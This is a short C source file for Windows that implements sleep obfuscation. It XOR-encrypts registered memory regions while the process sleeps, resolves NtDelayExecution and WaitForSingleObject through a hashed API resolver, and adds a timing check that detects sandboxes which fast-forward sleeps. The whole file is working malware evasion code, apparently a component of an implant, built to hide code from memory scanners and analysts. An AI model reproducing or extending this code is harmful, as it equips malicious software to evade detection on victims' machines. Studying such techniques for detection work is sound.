#include <windows.h>
#include "obfsleep.h"
#include "resolver.h"

#define OBF_MAX_REGIONS 8
#define OBF_KEY_LEN     16

typedef NTSTATUS (NTAPI *tNtDelayExecution)(BOOLEAN, PLARGE_INTEGER);

typedef struct { void *p; size_t n; } OBF_RGN;
static OBF_RGN  g_rgn[OBF_MAX_REGIONS];
static int       g_nrgn;

void ObfRegister(void *ptr, size_t size) {
    if (g_nrgn < OBF_MAX_REGIONS) {
        g_rgn[g_nrgn].p = ptr;
        g_rgn[g_nrgn].n = size;
        g_nrgn++;
    }
}

static void ObfXorRegions(const BYTE *key) {
    for (int i = 0; i < g_nrgn; i++) {
        BYTE *b = (BYTE *)g_rgn[i].p;
        for (size_t j = 0; j < g_rgn[i].n; j++)
            b[j] ^= key[j & (OBF_KEY_LEN - 1)];
    }
}

static void ObfGenKey(BYTE *key) {
    DWORD t = GetTickCount();
    DWORD pid = GetCurrentProcessId();
    for (int i = 0; i < OBF_KEY_LEN; i++) {
        t = t * 1103515245u + 12345u;
        key[i] = (BYTE)((t >> 16) ^ (pid >> (i & 3)));
    }
}

void ObfSleep(DWORD dwMs) {
    BYTE key[OBF_KEY_LEN];
    ObfGenKey(key);

    if (g_nrgn > 0)
        ObfXorRegions(key);

    tNtDelayExecution pDelay = (tNtDelayExecution)(void *)
        RslrResolve(H_MOD_NTDLL, H_FN_NTDELAYEXECUTION);

    if (pDelay) {
        LARGE_INTEGER li;
        li.QuadPart = -(LONGLONG)dwMs * 10000;
        pDelay(FALSE, &li);
    } else {
        typedef DWORD (WINAPI *tWfso)(HANDLE, DWORD);
        tWfso pWfso = (tWfso)(void *)
            RslrResolve(H_MOD_KERNEL32, H_FN_WAITFORSINGLEOBJECT);
        if (pWfso) {
            HANDLE hEvt = CreateEventA(NULL, TRUE, FALSE, NULL);
            if (hEvt) { pWfso(hEvt, dwMs); CloseHandle(hEvt); }
        }
    }

    if (g_nrgn > 0)
        ObfXorRegions(key);

    SecureZeroMemory(key, sizeof(key));
}

BOOL ObfTimingCheck(void) {
    DWORD t1 = GetTickCount();
    ObfSleep(300);
    DWORD elapsed = GetTickCount() - t1;
    return elapsed < 200;
}
